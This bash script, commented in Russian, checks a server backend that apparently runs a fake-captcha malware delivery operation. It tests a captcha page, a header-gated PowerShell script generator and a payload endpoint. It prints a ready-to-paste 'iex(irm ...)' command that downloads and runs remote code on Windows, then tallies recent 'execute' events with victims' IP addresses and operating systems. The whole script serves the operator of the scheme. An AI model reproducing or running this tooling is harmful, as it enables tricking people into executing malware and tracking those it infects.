#!/bin/bash
# ПОЛНАЯ ПРОВЕРКА - запусти на сервере

cd /var/www/html

echo "=========================================="
echo "  ПОЛНАЯ ПРОВЕРКА ВСЕГО"
echo "=========================================="
echo ""

# 1. ПРИМЕНЕНИЕ ИНДЕКСОВ
echo "=== 1. ПРИМЕНЕНИЕ ИНДЕКСОВ ==="
php tools/apply_indexes.php
echo ""

# 2. ПРАВА ДОСТУПА
echo "=== 2. ИСПРАВЛЕНИЕ ПРАВ ==="
chmod -R 775 storage/
chown -R www-data:www-data storage/
echo "✓ Права исправлены"
echo ""

# 3. ТЕСТИРОВАНИЕ ENDPOINTS
echo "=== 3. ТЕСТИРОВАНИЕ ENDPOINTS ==="

# Получаем первый токен
TOKEN=$(sqlite3 storage/traffic.db "SELECT token FROM files LIMIT 1" 2>/dev/null || echo "")
DOMAIN=$(grep -E "ServerName|ServerAlias" /etc/apache2/sites-enabled/*.conf 2>/dev/null | grep -v '#' | head -n1 | awk '{print $NF}' | tr -d ';')

if [ -z "$DOMAIN" ]; then
    DOMAIN=$(php -r "try{\$pdo=new PDO('sqlite:storage/traffic.db');\$s=\$pdo->query('SELECT domain FROM traffic ORDER BY created_at DESC LIMIT 1');\$r=\$s->fetch();echo \$r?explode(':',(string)\$r['domain'])[0]:'';}catch(Exception \$e){}" 2>/dev/null)
fi

if [ -z "$DOMAIN" ]; then
    DOMAIN="localhost"
fi

echo "Домен: $DOMAIN"
echo "Токен: $TOKEN"
echo ""

if [ -n "$TOKEN" ]; then
    # Тест капчи
    echo "Тест 1: Капча"
    curl -s -o /dev/null -w "  HTTP %{http_code}\n" "http://localhost/$TOKEN" -H "Host: $DOMAIN"
    
    # Тест PowerShell скрипта
    echo "Тест 2: PowerShell скрипт (/hex/$TOKEN)"
    SCRIPT=$(curl -s "http://localhost/hex/$TOKEN" -H "Host: $DOMAIN" -H "User-Agent: WUA/test" -H "X-WUA: test" | head -c 150)
    if [ -n "$SCRIPT" ]; then
        echo "  ✓ Скрипт генерируется:"
        echo "  ${SCRIPT}..."
    else
        echo "  ✗ Скрипт пустой!"
    fi
    
    # Тест payload
    echo "Тест 3: Payload endpoint"
    curl -s -o /dev/null -w "  HTTP %{http_code}\n" "http://localhost/p?t=$TOKEN" -H "Host: $DOMAIN"
    
    echo ""
    echo "=== ГЕНЕРАЦИЯ ТЕСТОВОЙ КОМАНДЫ ==="
    ONCE=$(openssl rand -hex 8)
    echo ""
    echo "КОМАНДА ДЛЯ POWERSHELL:"
    echo ""
    echo "iex(irm 'https://$DOMAIN/hex/$TOKEN' -UserAgent 'WUA/$ONCE' -Headers @{'X-WUA'='$ONCE'})"
    echo ""
    echo "Скопируй эту команду и вставь в PowerShell на Windows!"
    echo ""
else
    echo "✗ Нет токенов в БД!"
    echo "Создай файл через Dashboard"
fi

echo ""
echo "=== 4. СТАТИСТИКА ==="
php -r "
\$pdo = new PDO('sqlite:storage/traffic.db');
\$s = \$pdo->query('SELECT COUNT(*) as cnt FROM traffic WHERE action=\"execute\" AND created_at > datetime(\"now\", \"-1 hour\")');
\$r = \$s->fetch();
echo 'Execute за час: ' . \$r['cnt'] . PHP_EOL;
\$s = \$pdo->query('SELECT datetime(created_at,\"localtime\") as t, ip, os FROM traffic WHERE action=\"execute\" ORDER BY created_at DESC LIMIT 5');
echo 'Последние 5:' . PHP_EOL;
while(\$r=\$s->fetch()){echo '  '.\$r['t'].' | '.\$r['ip'].' | '.\$r['os'].PHP_EOL;}
"

echo ""
echo "✓ ПРОВЕРКА ЗАВЕРШЕНА"
